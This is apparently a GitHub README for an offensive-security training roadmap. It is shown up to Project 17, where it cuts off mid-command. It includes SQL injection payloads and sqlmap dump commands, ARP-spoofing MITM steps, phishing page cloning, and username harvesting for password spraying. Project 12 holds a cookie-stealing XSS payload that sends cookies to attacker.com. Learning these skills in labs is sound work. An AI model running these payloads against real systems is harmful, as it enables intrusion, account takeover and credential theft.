# 🔴 Red Team Arsenal: 100 Cybersecurity Projects
### From Zero to Elite Threat Actor — A Complete Practical Roadmap

<div align="center">

```
██████╗ ███████╗██████╗     ████████╗███████╗ █████╗ ███╗   ███╗
██╔══██╗██╔════╝██╔══██╗    ╚══██╔══╝██╔════╝██╔══██╗████╗ ████║
██████╔╝█████╗  ██║  ██║       ██║   █████╗  ███████║██╔████╔██║
██╔══██╗██╔══╝  ██║  ██║       ██║   ██╔══╝  ██╔══██║██║╚██╔╝██║
██║  ██║███████╗██████╔╝       ██║   ███████╗██║  ██║██║ ╚═╝ ██║
╚═╝  ╚═╝╚══════╝╚═════╝        ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝
```

![GitHub stars](https://img.shields.io/github/stars/vamanparmar/red-team-arsenal?style=for-the-badge&color=ff0000)
![License](https://img.shields.io/badge/License-MIT-red?style=for-the-badge)
![Projects](https://img.shields.io/badge/Projects-100-darkred?style=for-the-badge)
![Level](https://img.shields.io/badge/Level-Beginner%20→%20Advanced-orange?style=for-the-badge)
![PRs Welcome](https://img.shields.io/badge/PRs-Welcome-brightgreen?style=for-the-badge)

> **⚠️ DISCLAIMER:** All projects are for **educational purposes only** and must be practiced in **legal, authorized environments** (CTFs, personal labs, HackTheBox, TryHackMe, etc.). Unauthorized use is **illegal** and unethical. Always get **written permission** before testing any system.

</div>

---

## 📋 Table of Contents

- [🗺️ Learning Path Overview](#-learning-path-overview)
- [🛠️ Prerequisites & Lab Setup](#-prerequisites--lab-setup)
- [📖 How to Use This Repository](#-how-to-use-this-repository)
- [🟢 Beginner Projects (1–35)](#-beginner-projects-135)
- [🟡 Intermediate Projects (36–70)](#-intermediate-projects-3670)
- [🔴 Advanced Projects (71–85)](#-advanced-projects-7185)
- [💀 Expert Projects (86–100)](#-expert-projects-86100)
- [🧰 Essential Tools & Resources](#-essential-tools--resources)
- [🏆 Certification Roadmap](#-certification-roadmap)
- [📚 Learning Resources](#-learning-resources)
- [⚖️ Legal & Ethical Guidelines](#-legal--ethical-guidelines)
- [🤝 Contributing](#-contributing)
- [👤 About the Author](#-about-the-author)

---

## 🗺️ Learning Path Overview

```
PHASE 1: FOUNDATIONS          PHASE 2: OFFENSIVE CORE         PHASE 3: ELITE
━━━━━━━━━━━━━━━━━━━━━━━━    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━   ━━━━━━━━━━━━━━━━━━━━━
  Networking Basics    ──►    Web App Pentesting        ──►   APT Simulation
  Linux Fundamentals   ──►    Network Exploitation      ──►   Custom C2 Frameworks
  Python Scripting     ──►    Privilege Escalation      ──►   0-Day Research
  Recon Techniques     ──►    Malware Basics            ──►   Red Team Ops
  Scanning & Enum      ──►    Post-Exploitation         ──►   Full Kill Chain
━━━━━━━━━━━━━━━━━━━━━━━━    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━   ━━━━━━━━━━━━━━━━━━━━━
  Projects: 1–35              Projects: 36–70                  Projects: 71–100
  Duration: 2–4 months        Duration: 3–6 months             Duration: 6–12 months
```

---

## 🛠️ Prerequisites & Lab Setup

### Required Tools
```bash
# Install VirtualBox or VMware
# Download Kali Linux (attacker machine)  https://www.kali.org/get-kali/
# Download Metasploitable 2/3 (target)    https://sourceforge.net/projects/metasploitable/
# Download DVWA                           https://dvwa.co.uk/
# Download VulnHub VMs                    https://www.vulnhub.com/

# Essential tool install on Kali
sudo apt update && sudo apt upgrade -y
sudo apt install -y nmap metasploit-framework burpsuite wireshark \
  sqlmap hydra john hashcat aircrack-ng gobuster nikto netcat \
  python3-pip git curl wget seclists enum4linux dnsrecon
```

### Recommended Lab Architecture
```
[Kali Linux VM] ←→ [Host-Only / NAT Network] ←→ [Target VMs]
                                                    ├── Metasploitable 2
                                                    ├── DVWA (Docker)
                                                    ├── VulnHub VMs
                                                    └── Windows Server (for AD labs)
```

### Online Platforms (No Setup Required)
- 🟦 **[TryHackMe](https://tryhackme.com)** — Beginner-friendly, browser-based labs
- 🟥 **[HackTheBox](https://hackthebox.com)** — Industry-standard CTF/pentest labs
- 🌐 **[PortSwigger Web Academy](https://portswigger.net/web-security)** — Best free web hacking training

---

## 📖 How to Use This Repository

> This repo is your **structured learning curriculum**, not just a list of ideas.

Each project card contains:

| Section | Purpose |
|---|---|
| 📋 **Info Table** | Difficulty, time, category, and tools at a glance |
| 📝 **Description** | What the project is and why it matters in real red team work |
| 🗓️ **Roadmap** | Day-by-day or week-by-week steps to complete the project |
| 💻 **How to Start** | Real commands and code to get you going immediately |
| 🖥️ **Lab Targets** | Specific HTB machines, THM rooms, and platforms to practice on |
| ✅ **What You Gain** | Exact skills you'll have after completing the project |

**Recommended workflow:**
```
[1] Read the description and roadmap fully before starting
[2] Set up your lab environment (Kali + target VM or online platform)
[3] Follow the roadmap — don't skip steps
[4] Use the "How to Start" commands to get hands-on immediately
[5] Take notes and screenshots throughout
[6] Write a personal writeup documenting what you learned
[7] Push your code/scripts to this repo under the project folder
[8] Check off the project and move to the next one
```

---

## 🟢 Beginner Projects (1–35)

> **Goal:** Build the foundational skills every red teamer must master.
> **Prerequisites:** Basic computer knowledge, curiosity, and a lab environment (Kali Linux VM + VulnHub/TryHackMe).

---

### 🔍 RECON & OSINT

---

#### Project 1: Passive OSINT Footprinting Tool

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1–2 Weeks |
| 🗂️ **Category** | OSINT / Reconnaissance |
| 🔧 **Tools** | Python · Shodan API · crt.sh · theHarvester · WHOIS |

**Description:** Build a Python script that automates passive reconnaissance on a target domain — gathering emails, subdomains, employee names, and social media profiles without ever touching the target directly.

**Roadmap:**
```
Week 1 — Foundations
  ├── [01] Learn OSINT fundamentals (passive vs active recon)
  ├── [02] Study tools: theHarvester, Maltego, Shodan, WHOIS
  ├── [03] Learn Python requests & BeautifulSoup for parsing
  └── [04] Build a basic domain WHOIS lookup script

Week 2 — Build & Automate
  ├── [05] Add email harvesting from search engines
  ├── [06] Integrate Shodan API for exposed services
  ├── [07] Add subdomain enumeration via crt.sh
  └── [08] Output all results to a structured JSON report
```

**💻 How to Start:**
```bash
# Install theHarvester
pip3 install theHarvester

# Gather emails, subdomains, IPs from public sources
theHarvester -d targetdomain.com -b google,bing,linkedin,shodan

# WHOIS lookup
whois targetdomain.com

# Shodan search (get free API key at shodan.io)
shodan search "hostname:targetdomain.com"
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [Passive Reconnaissance](https://tryhackme.com/room/passiverecon) room
- 🟥 **HackTheBox:** Any active `Easy` machine — run full passive recon before touching it
- 🌐 **Bug Bounty:** `bugcrowd.com` or `hackerone.com` — pick a program and recon their in-scope domains

**✅ What You Gain:**
```
After this project you can:
  ✔  Perform real bug bounty recon like a professional
  ✔  Build automated OSINT pipelines in Python
  ✔  Map an organization's entire external attack surface
  ✔  Produce structured recon reports for pentest engagements
  ✔  Understand what attackers see before they ever touch your systems
```

---

#### Project 2: Google Dork Scanner

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | OSINT / Information Gathering |
| 🔧 **Tools** | Python · SerpAPI · Exploit-DB GHDB |

**Description:** Create a tool that automates Google Dorking to find exposed admin panels, sensitive files, login pages, and misconfigured servers across the internet.

**Roadmap:**
```
Day 1–2: Study Google Dork syntax (filetype:, inurl:, intitle:, site:)
Day 3–4: Build a Python script to automate dork queries via SerpAPI
Day 5:   Build a dork database file (top 100 dorks from GHDB)
Day 6–7: Parse and categorize results, export findings to CSV
```

**💻 How to Start:**
```python
# Install dependencies
pip3 install requests serpapi

# Basic Google dork via SerpAPI
import requests

def google_dork(dork, api_key):
    url = "https://serpapi.com/search"
    params = {"q": dork, "api_key": api_key, "engine": "google"}
    resp = requests.get(url, params=params)
    return resp.json().get("organic_results", [])

# Example dorks
dorks = [
    'site:target.com filetype:pdf',
    'intitle:"index of" site:target.com',
    'inurl:admin site:target.com',
    'site:target.com ext:sql OR ext:bak'
]
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [Google Dorking](https://tryhackme.com/room/googledorking) room
- 🌐 **Exploit-DB:** [Google Hacking Database (GHDB)](https://www.exploit-db.com/google-hacking-database)
- 🎯 **Bug Bounty:** Use your dork scanner on in-scope bug bounty domains

**✅ What You Gain:**
```
After this project you can:
  ✔  Find exposed sensitive files without touching a server
  ✔  Automate recon tasks that professionals do manually
  ✔  Understand how attackers discover low-hanging fruit
  ✔  Build a personal dork database for future engagements
  ✔  Contribute findings to bug bounty programs
```

---

#### Project 3: Metadata Extraction Tool

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3–5 Days |
| 🗂️ **Category** | OSINT / Digital Forensics |
| 🔧 **Tools** | Python · ExifTool · PyPDF2 · Pillow |

**Description:** Build a tool that extracts metadata from public documents (PDFs, images, Office files) to reveal author names, software versions, GPS coordinates, and internal file paths — all without the target knowing.

**Roadmap:**
```
Day 1: Learn what metadata is and why it matters in recon
Day 2: Study ExifTool and PyPDF2/pdfminer
Day 3: Build Python script to extract EXIF data from images
Day 4: Add PDF and DOCX metadata extraction
Day 5: Auto-generate a metadata report with risk analysis
```

**💻 How to Start:**
```bash
# Install ExifTool
sudo apt install libimage-exiftool-perl

# Extract metadata from any file
exiftool image.jpg
exiftool document.pdf
exiftool -r ./target_files/  # Recursive scan
```
```python
# Python metadata extraction
from PIL import Image
from PIL.ExifTags import TAGS

def extract_exif(image_path):
    image = Image.open(image_path)
    exif_data = image._getexif()
    if exif_data:
        for tag_id, value in exif_data.items():
            tag = TAGS.get(tag_id, tag_id)
            print(f"{tag}: {value}")

extract_exif("target.jpg")
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [OhSINT](https://tryhackme.com/room/ohsint) — a challenge built entirely around image metadata
- 🎯 **CTF Practice:** PicoCTF has multiple metadata-based OSINT challenges
- 🌐 **Bug Bounty:** Download public PDFs from target company websites and extract leaked internal data

**✅ What You Gain:**
```
After this project you can:
  ✔  Extract hidden intelligence from publicly available files
  ✔  Find leaked internal paths, usernames, and software versions
  ✔  Locate GPS coordinates from photos in OSINT investigations
  ✔  Write automated document analysis scripts
  ✔  Perform forensic metadata analysis in CTFs and real engagements
```

---

#### Project 4: Shodan Recon Dashboard

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1–2 Weeks |
| 🗂️ **Category** | OSINT / Attack Surface Mapping |
| 🔧 **Tools** | Python · Shodan API · Flask |

**Description:** Use the Shodan API to build a dashboard that searches for exposed services, open ports, default credentials, and vulnerable software versions for a given IP range or organization.

**Roadmap:**
```
Week 1 — Core Tool
  ├── [01] Get Shodan API key (free tier at shodan.io)
  ├── [02] Learn Shodan search filters and operators
  ├── [03] Build CLI tool to query Shodan by IP/org/ASN
  └── [04] Pull open ports, banners, and CVE associations

Week 2 — Dashboard
  ├── [05] Build a simple web dashboard with Flask + HTML
  ├── [06] Add historical data and geolocation mapping
  └── [07] Add alerting for critical/exposed findings
```

**💻 How to Start:**
```python
import shodan

SHODAN_API_KEY = "YOUR_API_KEY"
api = shodan.Shodan(SHODAN_API_KEY)

# Search for org
results = api.search('org:"Target Company"')
for result in results['matches']:
    print(f"IP: {result['ip_str']}  Port: {result['port']}")
    print(f"Banner: {result['data'][:100]}")
    print("---")

# Search for vulnerable services
vuln_results = api.search('vuln:CVE-2021-44228')  # Log4Shell example
```

**🖥️ Real Lab Targets:**
- 🔍 **Shodan:** Search `org:"your-target-company"` on in-scope bug bounty programs
- 🟦 **TryHackMe:** [Shodan.io](https://tryhackme.com/room/shodan) room
- 🎯 **HackTheBox:** Use Shodan to pre-enumerate any HTB machine's IP before hacking it

**✅ What You Gain:**
```
After this project you can:
  ✔  Map an organization's entire internet-exposed attack surface
  ✔  Find default credentials on exposed IoT and network devices
  ✔  Build a real-time external monitoring tool for any company
  ✔  Correlate open ports with known CVEs automatically
  ✔  Perform attack surface mapping like professional red teamers
```

---

#### Project 5: LinkedIn Employee Harvester

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | OSINT / Social Engineering Prep |
| 🔧 **Tools** | Python · Namemash · theHarvester |

**Description:** Build a tool to enumerate employees of a target organization from LinkedIn, generating a username wordlist for later use in password spraying and targeted phishing campaigns.

**Roadmap:**
```
Day 1–2: Study LinkedIn scraping techniques and ethical/legal boundaries
Day 3–4: Build script using LinkedIn API or public search to gather names
Day 5–6: Generate username formats (john.doe, jdoe, john_doe, j.doe)
Day 7:   Export wordlist for use in Hydra/Spray/CrackMapExec
```

**💻 How to Start:**
```bash
# theHarvester can pull LinkedIn names
theHarvester -d targetcompany.com -b linkedin

# Use namemash.py to generate username formats
# https://gist.github.com/superkojiman/11076951
python3 namemash.py names.txt > usernames.txt

# Feed into password spray tool (see Project 35)
crackmapexec smb 192.168.1.10 -u usernames.txt -p 'Winter2024!'
```

**✅ What You Gain:**
```
After this project you can:
  ✔  Enumerate all employees of any organization passively
  ✔  Generate targeted username wordlists for password attacks
  ✔  Understand how spear-phishing targets are selected
  ✔  Automate social media OSINT gathering
  ✔  Build the recon layer of a full social engineering campaign
```

---

### 🌐 NETWORKING & SCANNING

---

#### Project 6: Custom Port Scanner

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Network Scanning |
| 🔧 **Tools** | Python · Scapy · Socket |

**Description:** Build your own Nmap-like port scanner from scratch in Python to understand how TCP/UDP scanning, SYN packets, and banner grabbing work under the hood.

**Roadmap:**
```
Day 1: Study TCP/IP 3-way handshake, SYN/ACK/RST packets
Day 2: Learn Python socket programming
Day 3: Build a basic TCP connect scanner
Day 4: Add SYN scanning using Scapy (stealth scan)
Day 5: Add service banner grabbing
Day 6: Add threading with concurrent.futures for speed
Day 7: Output results in clean JSON/XML format
```

**💻 How to Start:**
```python
import socket
import threading
from queue import Queue

target = "192.168.1.10"
queue = Queue()
open_ports = []

def scan_port(port):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((target, port))
        if result == 0:
            open_ports.append(port)
            print(f"[+] Port {port} OPEN")
        sock.close()
    except: pass

def worker():
    while not queue.empty():
        port = queue.get()
        scan_port(port)
        queue.task_done()

for port in range(1, 1025):
    queue.put(port)

threads = [threading.Thread(target=worker) for _ in range(100)]
for t in threads: t.start()
queue.join()
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [Nmap](https://tryhackme.com/room/furthernmap) room
- 🟥 **HackTheBox:** Run your scanner against any HTB machine and compare results to Nmap
- 💻 **VulnHub:** [Metasploitable 2](https://www.vulnhub.com/entry/metasploitable-2,29/)

**✅ What You Gain:**
```
After this project you can:
  ✔  Understand exactly how port scanning works at the packet level
  ✔  Build custom scanning tools tailored to specific engagements
  ✔  Explain TCP/UDP scanning techniques in interviews
  ✔  Identify open services and grab version banners automatically
  ✔  Bypass basic firewall rules with SYN/stealth scanning
```

---

#### Project 7: Network Packet Analyzer

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Network Analysis |
| 🔧 **Tools** | Python · Scapy · Wireshark · tcpdump |

**Description:** Build a packet sniffer that captures and analyzes live network traffic — extracting HTTP requests, DNS queries, cookies, and credentials sent in plaintext.

**Roadmap:**
```
Day 1: Learn OSI Model layers and packet structure
Day 2: Study Scapy basics for packet capture and parsing
Day 3: Capture and display live packets on your interface
Day 4: Parse HTTP traffic — extract URLs, headers, cookies
Day 5: Extract and log DNS queries in real time
Day 6: Add filtering, searching, and packet replay features
Day 7: Export captured traffic to PCAP for Wireshark analysis
```

**💻 How to Start:**
```bash
# Capture with tcpdump (CLI)
sudo tcpdump -i eth0 -w capture.pcap

# Filter HTTP traffic
sudo tcpdump -i eth0 port 80 -A

# Filter by host
sudo tcpdump -i eth0 host 192.168.1.10 -w target_traffic.pcap

# Open in Wireshark for analysis
wireshark capture.pcap

# Wireshark display filters
# http.request.method == "POST"
# ftp.request.command == "USER" || ftp.request.command == "PASS"
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [Wireshark: The Basics](https://tryhackme.com/room/wiresharkthebasics)
- 💻 **VulnHub:** Run sniffer while attacking Metasploitable 2 to capture your own traffic
- 🎯 **CTF:** PicoCTF and CTFtime.org have PCAP analysis challenges

**✅ What You Gain:**
```
After this project you can:
  ✔  Capture and analyze live network traffic programmatically
  ✔  Extract plaintext credentials from unencrypted protocols
  ✔  Understand how IDS/IPS detects malicious traffic
  ✔  Analyze PCAP files from CTFs and real incident investigations
  ✔  Build a foundation for MITM attacks and traffic manipulation
```

---

#### Project 8: ARP Spoofing & MITM Tool

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Network Attacks |
| 🔧 **Tools** | Python · Scapy · arpspoof · ettercap |

**Description:** Build an ARP spoofing tool to position yourself as a Man-in-the-Middle between a victim and gateway on a local network — intercepting and reading all traffic that passes through you.

**Roadmap:**
```
Day 1–2: Learn ARP protocol and ARP cache poisoning theory
Day 3:   Build ARP spoof script using Scapy — send crafted ARP replies
Day 4:   Enable IP forwarding on Kali (sysctl net.ipv4.ip_forward=1)
Day 5:   Capture intercepted plaintext traffic with Scapy/tcpdump
Day 6:   Study SSL stripping theory and HSTS bypass
Day 7:   Test full attack chain in isolated lab
```

**💻 How to Start:**
```bash
# Enable IP forwarding
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# ARP spoof — Terminal 1: poison the gateway
sudo arpspoof -i eth0 -t 192.168.1.100 192.168.1.1

# ARP spoof — Terminal 2: poison the victim
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.100

# Capture traffic with Wireshark simultaneously
# OR use ettercap (GUI)
sudo ettercap -G
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [ARP Spoofing](https://tryhackme.com/room/layer2) and [Intro to LAN](https://tryhackme.com/room/introtolan)
- 🔬 **Home Lab:** Use VirtualBox host-only network with 2 VMs (attacker + victim)

**✅ What You Gain:**
```
After this project you can:
  ✔  Execute a full Man-in-the-Middle attack on a local network
  ✔  Intercept and read unencrypted HTTP, FTP, and Telnet traffic
  ✔  Understand how ARP-based network attacks work at the packet level
  ✔  Build a foundation for credential sniffing and traffic injection
```

---

#### Project 9: DNS Enumeration & Subdomain Discovery

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | DNS Recon |
| 🔧 **Tools** | dnsenum · dnsrecon · gobuster · subfinder |

**Description:** Enumerate DNS records, discover subdomains, and identify zone transfer vulnerabilities on target domains.

**Roadmap:**
```
Day 1–2: Learn DNS record types (A, MX, CNAME, TXT, NS, SOA)
Day 3:   Perform zone transfer attacks (AXFR)
Day 4:   Brute-force subdomains with wordlists
Day 5:   Automate full DNS recon pipeline in Python
```

**💻 How to Start:**
```bash
# Install tools
sudo apt install dnsrecon dnsenum

# DNS enumeration
dnsrecon -d targetdomain.com -t std

# Subdomain brute force
gobuster dns -d targetdomain.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt

# Zone transfer attempt
dnsrecon -d targetdomain.com -t axfr

# Install and use subfinder
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
subfinder -d targetdomain.com
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [DNS in Detail](https://tryhackme.com/room/dnsindetail) room
- 🟥 **HackTheBox:** Any machine with a domain — always run DNS enum first

**✅ What You Gain:**
```
After this project you can:
  ✔  Discover hidden subdomains and forgotten assets
  ✔  Perform zone transfer attacks on misconfigured DNS servers
  ✔  Build an automated subdomain enumeration pipeline
  ✔  Map the full DNS footprint of any organization
```

---

#### Project 10: Vulnerability Scanner with OpenVAS / Nessus

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Vulnerability Assessment |
| 🔧 **Tools** | OpenVAS · Nessus Essentials · Nmap scripts |

**Description:** Run automated vulnerability scans against lab targets and analyze results to identify exploitable vulnerabilities — a core skill for every pentest engagement.

**💻 How to Start:**
```bash
# Install OpenVAS on Kali
sudo apt install openvas
sudo gvm-setup
sudo gvm-start
# Access web UI at: https://127.0.0.1:9392

# OR use Nessus Essentials (free for 16 IPs)
# Download from: https://www.tenable.com/products/nessus/nessus-essentials

# Nmap vulnerability scripts (quick alternative)
nmap --script vuln 192.168.1.10
nmap --script=smb-vuln* 192.168.1.10
```

**🖥️ Real Lab Targets:**
- 💻 **VulnHub:** Metasploitable 2 — scan it and match findings to actual exploits
- 🟦 **TryHackMe:** [Vulnerability Management](https://tryhackme.com/room/vulnerabilitymanagement)

---

### 🌐 WEB APPLICATION SECURITY

---

#### Project 11: SQL Injection Lab (Manual + Automated)

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | Web Security / OWASP A03 |
| 🔧 **Tools** | DVWA · sqlmap · Burp Suite |

**Description:** Set up a vulnerable web application and manually exploit SQL injection — from UNION-based attacks to blind and time-based SQLi — then automate with sqlmap.

**Roadmap:**
```
Week 1 — Manual Exploitation
  ├── [01] Deploy DVWA in Docker
  ├── [02] Learn SQL basics (SELECT, WHERE, UNION, ORDER BY)
  ├── [03] Manually exploit in-band (UNION-based) SQLi
  └── [04] Extract databases, tables, and user data via UNION

Week 2 — Advanced Techniques
  ├── [05] Practice Blind Boolean-based SQLi (true/false responses)
  ├── [06] Practice Time-Based Blind SQLi (SLEEP/WAITFOR)
  ├── [07] Automate with sqlmap and understand every flag it uses
  └── [08] Write a manual SQLi testing methodology checklist
```

**💻 How to Start:**
```bash
# Setup DVWA (Docker)
docker run --rm -it -p 80:80 vulnerables/web-dvwa

# Manual SQLi payloads
' OR '1'='1
' OR 1=1 -- -
' UNION SELECT NULL, NULL -- 
' UNION SELECT @@version, NULL -- 
' UNION SELECT table_name, NULL FROM information_schema.tables -- 

# Automated: sqlmap
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=your_session; security=low" --dbs

# Dump database tables
sqlmap -u "http://localhost/..." --cookie="..." -D dvwa --tables

# Dump table data
sqlmap -u "http://localhost/..." --cookie="..." -D dvwa -T users --dump
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [SQL Injection](https://tryhackme.com/room/sqlinjectionlm)
- 🟥 **HackTheBox:** `Union` · `Jarvis` · `Querier`
- 🌐 **PortSwigger:** [All 18 SQL Injection labs](https://portswigger.net/web-security/sql-injection)

**✅ What You Gain:**
```
After this project you can:
  ✔  Manually exploit all types of SQL injection without tools
  ✔  Extract entire databases using UNION and blind SQLi
  ✔  Use sqlmap confidently and understand what it's doing
  ✔  Write SQLi findings in a professional pentest report
  ✔  Identify and exploit SQLi in real bug bounty targets
```

---

#### Project 12: XSS Payload Arsenal

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Web Security / OWASP A03 |
| 🔧 **Tools** | Burp Suite · DVWA · XSStrike · Dalfox |

**Description:** Build a personal XSS payload library and manually exploit reflected, stored, and DOM-based Cross-Site Scripting in DVWA — then escalate to cookie theft and session hijacking.

**Roadmap:**
```
Day 1: Understand how browsers parse and execute HTML/JavaScript
Day 2: Exploit reflected XSS manually in DVWA (all security levels)
Day 3: Exploit stored XSS — persistent attack on all users
Day 4: Learn and exploit DOM-based XSS
Day 5: Study CSP bypass techniques and input filter bypasses
Day 6: Build a personal XSS payload library (200+ payloads)
Day 7: Set up a cookie stealer server (Burp Collaborator / lab only)
```

**💻 How to Start:**
```
# Setup DVWA, set security to LOW
# Navigate to: XSS (Reflected) section

# Test basic XSS payload
<script>alert('XSS')</script>

# Cookie stealing payload
<script>document.location='http://attacker.com/steal.php?c='+document.cookie</script>

# Stored XSS — inject into comment field
<img src=x onerror="alert('Stored XSS')">

# DOM-based XSS
#"><img src=x onerror=alert(1)>

# Use Burp Suite to intercept and modify requests
# Set up Burp Proxy → Intercept ON → modify payload in transit
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [Cross-site Scripting](https://tryhackme.com/room/xss)
- 🌐 **PortSwigger:** [All 30 XSS labs](https://portswigger.net/web-security/cross-site-scripting)
- 🟥 **HackTheBox:** `Templated` · `Postman`

**✅ What You Gain:**
```
After this project you can:
  ✔  Identify and exploit all three types of XSS vulnerabilities
  ✔  Steal session cookies and perform account takeovers via XSS
  ✔  Bypass common input filters and Content Security Policies
  ✔  Build a reusable XSS payload library for future engagements
  ✔  Report XSS findings with proper PoC for bug bounty programs
```

---

#### Project 13: Directory & File Brute Forcer

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 5 Days |
| 🗂️ **Category** | Web Reconnaissance |
| 🔧 **Tools** | gobuster · feroxbuster · dirb · SecLists |

**Description:** Discover hidden directories, files, and admin panels on web servers through wordlist-based brute forcing — step one on every web target.

**💻 How to Start:**
```bash
# Install SecLists wordlists
sudo apt install seclists

# Gobuster directory scan
gobuster dir -u http://192.168.1.10 \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,html,txt,bak

# Feroxbuster (recursive)
feroxbuster -u http://192.168.1.10 \
  -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt

# DIRB basic scan
dirb http://192.168.1.10 /usr/share/dirb/wordlists/common.txt
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [Content Discovery](https://tryhackme.com/room/contentdiscovery)
- 🟥 **HackTheBox:** Every single machine — directory busting is step one on every web target

---

#### Project 14: Web Server Scanning with Nikto

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3–4 Days |
| 🗂️ **Category** | Web Reconnaissance |
| 🔧 **Tools** | nikto · curl |

**Description:** Use Nikto to perform comprehensive web server scanning for misconfigurations, outdated software, and known vulnerabilities.

**💻 How to Start:**
```bash
# Basic scan
nikto -h http://192.168.1.10

# Scan specific port
nikto -h http://192.168.1.10 -p 8080

# Scan with SSL
nikto -h https://192.168.1.10 -ssl

# Save HTML report
nikto -h http://192.168.1.10 -o report.html -Format html

# Tuning options (XSS + SQLi only)
nikto -h http://192.168.1.10 -Tuning 4,9
```

---

#### Project 15: Phishing Page Cloner Lab

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Social Engineering (Authorized Lab Only) |
| 🔧 **Tools** | SET · HTTrack · Python Flask |

**Description:** Clone a login page and set up a credential harvesting server in your internal lab to understand phishing mechanics — for authorized simulation only.

**💻 How to Start:**
```bash
# Launch Social Engineering Toolkit
sudo setoolkit
# 1) Social-Engineering Attacks
# 2) Website Attack Vectors
# 3) Credential Harvester Attack Method
# 2) Site Cloner
# Enter your IP: 192.168.1.5
# URL to clone: http://example.com

# Manual clone with HTTrack
httrack "http://example.com" -O ./cloned_site

# Host with Python
cd cloned_site && python3 -m http.server 80
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [Phishing](https://tryhackme.com/room/phishingyl) room

---

### 🔐 PASSWORD ATTACKS

---

#### Project 16: Hash Cracking with Hashcat & John

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Password Attacks |
| 🔧 **Tools** | Hashcat · John the Ripper |

**Description:** Crack MD5, SHA1, NTLM, and bcrypt hashes using dictionary attacks, rule-based attacks, and mask attacks.

**Roadmap:**
```
Day 1: Understand hash types — MD5, SHA1, NTLM, bcrypt, Kerberos
Day 2: Practice dictionary attacks with John and Hashcat
Day 3: Learn and apply Hashcat rule sets (best64, leetspeak)
Day 4: Practice mask attacks (brute force known patterns)
Day 5: Build a personal hash-cracking cheat sheet
```

**💻 How to Start:**
```bash
# Identify hash type
hashid '$1$xyz$hashedvalue'

# John the Ripper — dictionary attack
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# John with rules
john --wordlist=/usr/share/wordlists/rockyou.txt --rules hashes.txt

# Hashcat MD5 dictionary attack (mode 0)
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt

# Hashcat with rules
hashcat -m 0 -r /usr/share/hashcat/rules/best64.rule hashes.txt wordlist.txt

# NTLM hashes (Windows) — mode 1000
hashcat -m 1000 ntlm_hashes.txt /usr/share/wordlists/rockyou.txt
```

**✅ What You Gain:**
```
After this project you can:
  ✔  Crack MD5, SHA1, NTLM, and even bcrypt hashes
  ✔  Apply rules to multiply wordlist effectiveness 10x
  ✔  Understand password storage security and why salting matters
  ✔  Crack passwords dumped during post-exploitation
  ✔  Build optimized GPU-accelerated cracking pipelines
```

---

#### Project 17: SSH & Service Brute Force

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3–4 Days |
| 🗂️ **Category** | Authentication Attacks |
| 🔧 **Tools** | Hydra · Medusa · ncrack |

**Description:** Perform credential stuffing and dictionary attacks against SSH, FTP, and web login services.

**💻 How to Start:**
```bash
# Hydra SSH brute force
hydra -l root -P /usr/share/wordlists/rockyou.txt \
